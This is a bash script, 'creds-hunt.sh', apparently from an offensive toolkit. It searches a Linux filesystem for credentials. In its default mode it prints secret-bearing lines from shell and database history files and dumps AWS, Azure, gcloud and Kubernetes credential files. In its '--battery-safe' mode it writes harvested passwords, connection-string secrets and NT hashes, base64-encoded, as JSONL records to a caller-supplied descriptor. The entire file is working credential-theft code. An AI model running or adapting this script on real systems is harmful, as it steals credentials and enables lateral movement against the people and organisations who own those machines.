#!/usr/bin/env bash
# creds-hunt.sh — grep the filesystem for credentials.
# Bare invocation retains the committed standalone behavior. The SSH battery
# explicitly selects --battery-safe for provenance-only stdout and JSONL.
set -u

if [[ "${1:-}" != "--battery-safe" ]]; then
    PATHS="/etc /opt /var/www /home /root /tmp /srv /usr/local /var/log"
    PATTERNS='pass(word|wd)\s*[=:]|secret\s*[=:]|api[_-]?key\s*[=:]|token\s*[=:]|aws_access_key|aws_secret|connectionstring|bearer\s+[a-z0-9]|BEGIN.*PRIVATE KEY'

    echo "=== High-value files by name ==="
    find $PATHS -xdev -type f \( \
        -name '*.env'      -o -name '.env'        -o -name '.env.*'        -o \
        -name 'web.config' -o -name 'app.config'  -o -name 'application*'  -o \
        -name '*.kdbx'     -o -name 'wp-config.php' -o -name 'configuration.php' -o \
        -name '*.pem'      -o -name '*.ppk'       -o -name 'id_rsa*'       -o \
        -name 'credentials' -o -name 'creds*'     -o -name '.npmrc'        -o \
        -name '.netrc'     -o -name '.aws'        -o -name 'config.json'   \
        \) 2>/dev/null | head -100

    echo
    echo "=== History files ==="
    for u in /root /home/*; do
        for h in .bash_history .zsh_history .mysql_history .psql_history .python_history; do
            f="$u/$h"
            [ -r "$f" ] || continue
            out=$(grep -EiI "$PATTERNS" "$f" 2>/dev/null | head -5)
            [ -n "$out" ] && { echo "--- $f ---"; echo "$out"; }
        done
    done

    echo
    echo "=== Greppable text files in $PATHS (top 200 hits) ==="
    grep -rEiI "$PATTERNS" $PATHS \
        --include='*.txt' --include='*.conf' --include='*.cnf' \
        --include='*.config' --include='*.json' --include='*.yml' --include='*.yaml' \
        --include='*.ini' --include='*.xml' --include='*.env' --include='*.properties' \
        --include='*.sh' --include='*.py' --include='*.rb' --include='*.js' --include='*.php' \
        2>/dev/null | head -200

    echo
    echo "=== Cloud-provider credentials ==="
    for f in ~/.aws/credentials ~/.aws/config /root/.aws/credentials /root/.aws/config \
             ~/.azure/credentials /root/.azure/credentials \
             ~/.config/gcloud/credentials.db /root/.config/gcloud/credentials.db; do
        [ -r "$f" ] && { echo "[+] $f"; head -10 "$f"; }
    done

    echo
    echo "=== Kubernetes contexts ==="
    for f in ~/.kube/config /root/.kube/config /var/lib/kubelet/kubeconfig; do
        [ -r "$f" ] && { echo "[+] $f"; head -20 "$f"; }
    done
    exit $?
fi

shift
set -o pipefail

PATHS="${ARANUM_HARVEST_ROOTS:-/etc /opt /var/www /home /root /tmp /srv /usr/local /var/log}"
MAX_HITS="${ARANUM_CREDS_MAX_HITS:-200}"
MAX_FILE_BYTES="${ARANUM_CREDS_MAX_FILE_BYTES:-1048576}"
HARVEST_FD="${ARANUM_HARVEST_FD:-}"
HARVEST_PREFIX="${ARANUM_HARVEST_PREFIX:-}"
SOURCE_HOST="${ARANUM_SOURCE_HOST:-$(hostname 2>/dev/null || printf unknown)}"
FS_ROOT="${ARANUM_FS_ROOT:-/}"
PATTERNS='pass(word|wd)\s*[=:]|secret\s*[=:]|api[_-]?key\s*[=:]|token\s*[=:]|aws_access_key|aws_secret|connectionstring|bearer\s+[a-z0-9]|BEGIN.*PRIVATE KEY|nthash\s*[=:]'

usage() {
    cat <<EOF
Usage: ${0##*/} --battery-safe [--paths 'DIR DIR ...'] [--max-hits N]

Environment:
  ARANUM_HARVEST_FD=N    caller-opened descriptor for harvest-1 JSONL
  ARANUM_FS_ROOT=DIR      prefix stripped from record source paths
EOF
}

while [[ $# -gt 0 ]]; do
    case "$1" in
        --paths) PATHS="${2:?--paths needs a value}"; shift 2 ;;
        --max-hits) MAX_HITS="${2:?--max-hits needs a value}"; shift 2 ;;
        -h|--help) usage; exit 0 ;;
        *) printf '%s: unknown arg: %s\n' "${0##*/}" "$1" >&2; exit 2 ;;
    esac
done
[[ "$MAX_HITS" =~ ^[0-9]+$ ]] && (( MAX_HITS > 0 && MAX_HITS <= 2000 )) || {
    printf '%s: --max-hits must be in 1..2000\n' "${0##*/}" >&2; exit 2;
}

json_escape() {
    local value="$1"
    value="${value//\\/\\\\}"
    value="${value//\"/\\\"}"
    value="${value//$'\n'/\\n}"
    value="${value//$'\r'/\\r}"
    value="${value//$'\t'/\\t}"
    printf '%s' "$value"
}

logical_path() {
    local path="$1" root="${FS_ROOT%/}"
    if [[ -n "$root" && "$root" != "/" && "$path" == "$root"/* ]]; then
        printf '/%s' "${path#"$root"/}"
    else
        printf '%s' "$path"
    fi
}

emit_record() {
    local kind="$1" user="$2" principal="$3" scope="$4" domain="$5" authority="$6"
    local credential_type="$7" proof="$8" secret="$9" path="${10}" confidence="${11}" bound="${12}"
    [[ "$HARVEST_FD" =~ ^[0-9]+$ ]] || return 0
    [[ -e "/proc/$$/fd/$HARVEST_FD" || -e "/dev/fd/$HARVEST_FD" ]] || return 0
    (( ${#secret} > 0 && ${#secret} <= 4096 )) || return 0
    local secret_b64
    secret_b64=$(printf '%s' "$secret" | base64 | tr -d '\n')
    printf '%s{"schema":"harvest-1","kind":"%s","user":"%s","principal":"%s","auth_scope":"%s","domain":"%s","authority":"%s","credential_type":"%s","os_auth_proof":"%s","secret_b64":"%s","source_host":"%s","source_path":"%s","confidence":"%s","bound":%s}\n' \
        "$HARVEST_PREFIX" "$kind" "$(json_escape "$user")" "$(json_escape "$principal")" "$scope" \
        "$(json_escape "$domain")" "$(json_escape "$authority")" "$credential_type" "$proof" \
        "$secret_b64" "$(json_escape "$SOURCE_HOST")" "$(json_escape "$path")" \
        "$confidence" "$bound" >&"$HARVEST_FD"
}

declare -a roots=()
for path in $PATHS; do
    [[ -e "$path" ]] && roots+=("$path")
done
if [[ ${#roots[@]} -eq 0 ]]; then
    printf '[!] no readable search roots from: %s\n' "$PATHS"
    exit 0
fi

echo "=== High-value files by name ==="
find "${roots[@]}" -xdev -type f \( \
    -name '*.env' -o -name '.env' -o -name '.env.*' -o \
    -name 'web.config' -o -name 'app.config' -o -name 'application*' -o \
    -name '*.kdbx' -o -name 'wp-config.php' -o -name 'configuration.php' -o \
    -name '*.pem' -o -name '*.ppk' -o -name 'id_rsa*' -o \
    -name 'credentials' -o -name 'creds*' -o -name '.npmrc' -o \
    -name '.netrc' -o -name '.aws' -o -name 'config.json' \
    \) 2>/dev/null | head -n "$MAX_HITS"

echo
echo "=== History files ==="
while IFS= read -r f; do
    [[ -r "$f" ]] || continue
    hits=$(grep -EicI "$PATTERNS" "$f" 2>/dev/null || true)
    (( hits > 0 )) && printf '%s (credential-like lines=%s; values withheld)\n' "$f" "$hits"
done < <(find "${roots[@]}" -xdev -type f \
          \( -name '.bash_history' -o -name '.zsh_history' -o -name '.mysql_history' \
             -o -name '.psql_history' -o -name '.python_history' \) \
          2>/dev/null | LC_ALL=C sort | head -n "$MAX_HITS")

echo
echo "=== Greppable text files in $PATHS (top $MAX_HITS hits) ==="
grep -rlEiI "$PATTERNS" "${roots[@]}" \
    --include='*.txt' --include='*.conf' --include='*.cnf' \
    --include='*.config' --include='*.json' --include='*.yml' --include='*.yaml' \
    --include='*.ini' --include='*.xml' --include='*.env' --include='*.properties' \
    --include='*.sh' --include='*.py' --include='*.rb' --include='*.js' --include='*.php' \
    2>/dev/null | head -n "$MAX_HITS" | sed 's/$/ (credential-like content; values withheld)/'

echo
echo "=== Structured embedded credentials ==="
seen=0
while IFS= read -r file; do
    [[ -r "$file" ]] || continue
    bytes=$(wc -c < "$file" 2>/dev/null) || continue
    (( bytes > 0 && bytes <= MAX_FILE_BYTES )) || continue
    source_path=$(logical_path "$file")
    while IFS= read -r line || [[ -n "$line" ]]; do
        (( seen < MAX_HITS )) || break 2

        # A connection string is a service credential even on localhost; it is
        # evidence-only unless an operator maps it outside this collector.
        if [[ "$line" =~ ://([^:@/[:space:]]+):([^@/[:space:]]+)@([^/[:space:]]+) ]]; then
            principal="${BASH_REMATCH[1]}"; secret="${BASH_REMATCH[2]}"; host="${BASH_REMATCH[3]}"
            printf '[+] embedded service credential: %s principal=%s authority=%s (value withheld)\n' \
                "$source_path" "$principal" "$host"
            emit_record password "$principal" "$principal" unknown "" "$host" \
                service "" "$secret" "$source_path" high false
            seen=$((seen + 1))
        fi

        # Explicit scoped records are useful for unattend/config exports while
        # avoiding any inference: auth_scope + principal + secret must coexist.
        scope=""; principal=""; password=""; nthash=""
        if [[ "$line" =~ auth_scope[[:space:]]*[:=][[:space:]]*(local|domain|machine) ]]; then
            scope="${BASH_REMATCH[1]}"
        fi
        if [[ "$line" =~ (principal|username|user)[[:space:]]*[:=][[:space:]]*([^[:space:];,]+) ]]; then
            principal="${BASH_REMATCH[2]}"
        fi
        if [[ "$line" =~ (password|passwd|pwd)[[:space:]]*[:=][[:space:]]*([^[:space:];,]+) ]]; then
            password="${BASH_REMATCH[2]}"
        fi
        if [[ "$line" =~ (nthash|ntlm)[[:space:]]*[:=][[:space:]]*([0-9A-Fa-f]{32}) ]]; then
            nthash="${BASH_REMATCH[2]}"
        fi
        if [[ -n "$scope" && -n "$principal" && -n "$password" ]]; then
            user="${principal##*\\}"; user="${user%%@*}"
            domain=""; authority=""; bound=false
            if [[ "$principal" == *\\* ]]; then domain="${principal%%\\*}"
            elif [[ "$principal" == *@* ]]; then domain="${principal##*@}"
            fi
            case "$scope" in
                domain) authority="$domain" ;;
                machine) authority="${domain:-$SOURCE_HOST}"; domain="" ;;
                local) authority="$SOURCE_HOST"; domain="" ;;
            esac
            scope=unknown; domain=""
            printf '[+] embedded service password: %s principal=%s (value withheld)\n' \
                "$source_path" "$principal"
            emit_record password "$user" "$principal" "$scope" "$domain" "$authority" \
                service "" "$password" "$source_path" high "$bound"
            seen=$((seen + 1))
        fi
        if [[ -n "$scope" && -n "$principal" && -n "$nthash" ]]; then
            user="${principal##*\\}"; user="${user%%@*}"
            domain=""; authority=""; bound=true
            if [[ "$principal" == *\\* ]]; then domain="${principal%%\\*}"
            elif [[ "$principal" == *@* ]]; then domain="${principal##*@}"
            fi
            case "$scope" in
                domain) authority="$domain"; [[ -n "$domain" ]] || bound=false ;;
                machine) authority="${domain:-$SOURCE_HOST}"; domain="" ;;
                local) authority="$SOURCE_HOST"; domain="" ;;
            esac
            printf '[+] scoped embedded NT hash: %s principal=%s scope=%s\n' \
                "$source_path" "$principal" "$scope"
            emit_record nthash "$user" "$principal" "$scope" "$domain" "$authority" \
                os-auth nt-hash-record "$nthash" "$source_path" high "$bound"
            seen=$((seen + 1))
        fi
    done < "$file"
done < <(find "${roots[@]}" -xdev -type f -size -"$((MAX_FILE_BYTES + 1))"c \
          \( -name '*.txt' -o -name '*.conf' -o -name '*.cnf' -o -name '*.config' \
             -o -name '*.json' -o -name '*.yml' -o -name '*.yaml' -o -name '*.ini' \
             -o -name '*.xml' -o -name '*.env' -o -name '*.properties' \
             -o -name '*.sh' -o -name '*.py' -o -name '*.rb' -o -name '*.js' \
             -o -name '*.php' \) \
          2>/dev/null | LC_ALL=C sort | head -n "$((MAX_HITS * 4))")

echo
echo "=== Cloud-provider credential file presence ==="
for f in "${FS_ROOT%/}"/home/*/.aws/credentials "${FS_ROOT%/}"/home/*/.aws/config \
         "${FS_ROOT%/}"/root/.aws/credentials "${FS_ROOT%/}"/root/.aws/config \
         "${FS_ROOT%/}"/home/*/.azure/credentials "${FS_ROOT%/}"/root/.azure/credentials \
         "${FS_ROOT%/}"/home/*/.config/gcloud/credentials.db \
         "${FS_ROOT%/}"/root/.config/gcloud/credentials.db; do
    [[ -r "$f" ]] && printf '[+] %s (readable; content not echoed here)\n' "$f"
done

echo
echo "=== Kubernetes context file presence ==="
for f in "${FS_ROOT%/}"/home/*/.kube/config "${FS_ROOT%/}"/root/.kube/config \
         "${FS_ROOT%/}"/var/lib/kubelet/kubeconfig; do
    [[ -r "$f" ]] && printf '[+] %s (readable; content not echoed here)\n' "$f"
done

exit 0
